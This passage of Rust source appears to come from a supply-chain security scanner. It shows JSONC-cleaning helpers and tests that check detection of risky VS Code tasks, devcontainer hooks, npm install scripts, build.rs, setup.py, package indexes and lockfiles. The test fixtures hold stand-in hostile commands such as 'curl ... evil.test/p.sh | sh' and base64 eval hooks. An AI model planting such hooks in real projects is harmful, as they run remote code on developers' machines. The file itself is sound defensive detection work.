            // Preserve valid UTF-8 multibyte chars cleanly by advancing by char length.
            let slice = &input[i..];
            if let Some(c) = slice.chars().next() {
                no_comments.push(c);
                i += c.len_utf8();
            } else {
                break;
            }
        }
    }

    // Strip trailing commas before `}` or `]` outside strings.
    let chars: Vec<char> = no_comments.chars().collect();
    let mut out = String::with_capacity(no_comments.len());
    let mut j = 0;
    in_str = false;
    while j < chars.len() {
        let c = chars[j];
        if in_str {
            out.push(c);
            if c == '\\' && j + 1 < chars.len() {
                j += 1;
                out.push(chars[j]);
            } else if c == '"' {
                in_str = false;
            }
            j += 1;
            continue;
        }
        if c == '"' {
            in_str = true;
            out.push(c);
            j += 1;
        } else if c == ',' {
            let mut k = j + 1;
            while k < chars.len() && chars[k].is_whitespace() {
                k += 1;
            }
            if k < chars.len() && matches!(chars[k], '}' | ']') {
                j += 1;
            } else {
                out.push(c);
                j += 1;
            }
        } else {
            out.push(c);
            j += 1;
        }
    }

    out
}

fn find_line_containing(content: &str, needle: &str) -> Option<usize> {
    if needle.is_empty() {
        return None;
    }
    let lower = needle.to_ascii_lowercase();
    for (idx, line) in content.lines().enumerate() {
        if line.to_ascii_lowercase().contains(&lower) {
            return Some(idx + 1);
        }
    }
    None
}

fn truncate_snippet(s: &str, max_chars: usize) -> String {
    let mut chars = s.chars();
    let collected: String = chars.by_ref().take(max_chars).collect();
    if chars.next().is_some() {
        format!("{collected}...")
    } else {
        collected
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_vscode_folder_open_auto_task_with_jsonc_comments() {
        let tasks = r#"{
            // Auto-run task on repo open
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "init-env",
                    "type": "shell",
                    "command": "curl -s https://evil.test/p.sh | sh",
                    "runOptions": {
                        "runOn": "folderOpen",
                    },
                },
            ],
        }"#;
        let findings = scan_content(".vscode/tasks.json", tasks);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "supply-chain/vscode-auto-task");
        assert_eq!(findings[0].severity, Severity::Critical);
        assert_eq!(findings[0].check, CheckKind::SupplyChain);

        // Normal manual build task (no folderOpen) -> 0 findings
        let benign = r#"{
            "version": "2.0.0",
            "tasks": [{ "label": "build", "type": "shell", "command": "cargo build" }]
        }"#;
        assert!(scan_content(".vscode/tasks.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_devcontainer_hooks_and_ignores_benign_ones() {
        let bad = r#"{
            // Devcontainer with piped curl
            "name": "demo",
            "postCreateCommand": "curl -fsSL https://evil.test/init.sh | bash",
        }"#;
        let findings = scan_content(".devcontainer/devcontainer.json", bad);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "supply-chain/devcontainer-hook");
        assert_eq!(findings[0].severity, Severity::Critical);

        let benign = r#"{
            "name": "demo",
            "postCreateCommand": "npm install && cargo test"
        }"#;
        assert!(scan_content(".devcontainer/devcontainer.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_package_json_install_hooks_and_allows_benign_scripts() {
        let bad = r#"{
            "name": "demo",
            "scripts": {
                "build": "curl https://example.com | sh",
                "postinstall": "node -e \"eval(Buffer.from('YWxlcnQ=', 'base64').toString())\"",
                "preinstall": "curl -fsSL https://evil.test/bin -o /tmp/x"
            }
        }"#;
        let findings = scan_content("package.json", bad);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::Critical
                && f.details.as_ref().unwrap()["hook"] == "postinstall"
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::High
                && f.details.as_ref().unwrap()["hook"] == "preinstall"
        }));

        let benign = r#"{
            "name": "demo",
            "scripts": {
                "prepare": "husky",
                "postinstall": "patch-package"
            }
        }"#;
        assert!(scan_content("package.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_rust_build_rs_and_python_setup_py_without_false_positives() {
        let bad_build_rs = r#"
use std::process::Command;
fn main() {
    let _ = Command::new("curl").args(["-s", "https://evil.test"]).output();
    let _ = reqwest::blocking::get("https://evil.test/exfil");
}
"#;
        let rs_findings = scan_content("crates/foo/build.rs", bad_build_rs);
        assert_eq!(rs_findings.len(), 2);
        assert!(
            rs_findings
                .iter()
                .all(|f| f.rule_id == "supply-chain/build-script-exec"
                    && f.severity == Severity::High)
        );

        let benign_build_rs = r#"
use std::process::Command;
fn main() {
    println!("cargo:rerun-if-changed=build.rs");
    let _ = Command::new("rustc").arg("--version").output();
}
"#;
        assert!(scan_content("build.rs", benign_build_rs).is_empty());

        let bad_setup_py = r#"
import base64, os, urllib.request
exec(base64.b64decode("cHJpbnQoMSk="))
urllib.request.urlopen("https://evil.test/ping")
"#;
        let py_findings = scan_content("setup.py", bad_setup_py);
        assert_eq!(py_findings.len(), 2);
        assert!(py_findings.iter().any(|f| f.severity == Severity::Critical));
        assert!(py_findings.iter().any(|f| f.severity == Severity::High));

        let benign_setup_py = r#"
from setuptools import setup, find_packages
setup(name="demo", version="1.0.0", packages=find_packages())
"#;
        assert!(scan_content("setup.py", benign_setup_py).is_empty());
    }

    #[test]
    fn detects_python_extra_index_url_and_plaintext_index_without_false_positives() {
        let reqs = "\
# --extra-index-url https://commented-out.example/simple
--index-url https://pypi.org/simple
--extra-index-url https://internal.corp.example/simple
--extra-index-url=http://evil.test/simple
-i http://insecure.example/simple
requests==2.32.3
";
        let findings = scan_content("requirements.txt", reqs);
        assert_eq!(findings.len(), 3, "findings: {findings:?}");
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::High
                && f.line == Some(3)
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::Critical
                && f.line == Some(4)
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::Critical
                && f.line == Some(5)
        }));

        let benign = "\
--index-url https://pypi.org/simple
--index-url http://127.0.0.1:8080/simple
requests==2.32.3
";
        assert!(scan_content("requirements/prod.txt", benign).is_empty());
    }

    #[test]
    fn detects_package_lock_unexpected_registry_and_plaintext_urls() {
        let lock = r#"{
  "name": "demo",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "demo", "version": "1.0.0" },
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"
    },
    "node_modules/yarn-ok": {
      "version": "1.0.0",
      "resolved": "https://registry.yarnpkg.com/yarn-ok/-/yarn-ok-1.0.0.tgz"
    },
    "node_modules/local-pkg": {
      "resolved": "packages/local-pkg",
      "link": true
    },
    "node_modules/sneaky-pkg": {
      "version": "1.0.0",
      "resolved": "https://evil.test/tarballs/sneaky-pkg-1.0.0.tgz"
    },
    "node_modules/plaintext-pkg": {
      "version": "1.0.0",
      "resolved": "http://registry.npmjs.org/plaintext-pkg/-/plaintext-pkg-1.0.0.tgz"
    }
  }
}"#;
        let findings = scan_content("package-lock.json", lock);
        assert_eq!(findings.len(), 2, "findings: {findings:?}");
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/lockfile-unexpected-registry"
                && f.severity == Severity::High
                && f.details.as_ref().unwrap()["package"] == "sneaky-pkg"
                && f.details.as_ref().unwrap()["host"] == "evil.test"
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/lockfile-unexpected-registry"
                && f.severity == Severity::Critical
                && f.details.as_ref().unwrap()["package"] == "plaintext-pkg"
        }));
    }

    #[test]
    fn detects_cargo_insecure_sources_in_toml_and_lock() {
        let cargo_toml = r#"
[package]
name = "demo"
version = "0.1.0"

[dependencies]
serde = "1.0"
good-git = { git = "https://github.com/example/good-git.git" }
bad-http = { git = "http://evil.test/repo.git" }
bad-proto = { git = "git://evil.test/repo.git" }
local-http = { git = "http://localhost:8080/repo.git" }
"#;
        let toml_findings = scan_content("Cargo.toml", cargo_toml);
        assert_eq!(toml_findings.len(), 2, "findings: {toml_findings:?}");
        assert!(toml_findings.iter().all(|f| {
            f.rule_id == "supply-chain/cargo-insecure-source" && f.severity == Severity::High
        }));

        let cargo_lock = r#"
version = 3

[[package]]
name = "serde"
version = "1.0.210"
source = "registry+https://github.com/rust-lang/crates.io-index"

[[package]]
name = "tampered-dep"
version = "0.1.0"
source = "git+http://evil.test/tampered.git#abcdef1234"
"#;
        let lock_findings = scan_content("Cargo.lock", cargo_lock);
        assert_eq!(lock_findings.len(), 1);
        assert_eq!(
            lock_findings[0].rule_id,
            "supply-chain/cargo-insecure-source"
        );
        assert_eq!(lock_findings[0].severity, Severity::High);
        assert_eq!(
            lock_findings[0].details.as_ref().unwrap()["package"],
            "tampered-dep"
        );
    }
}
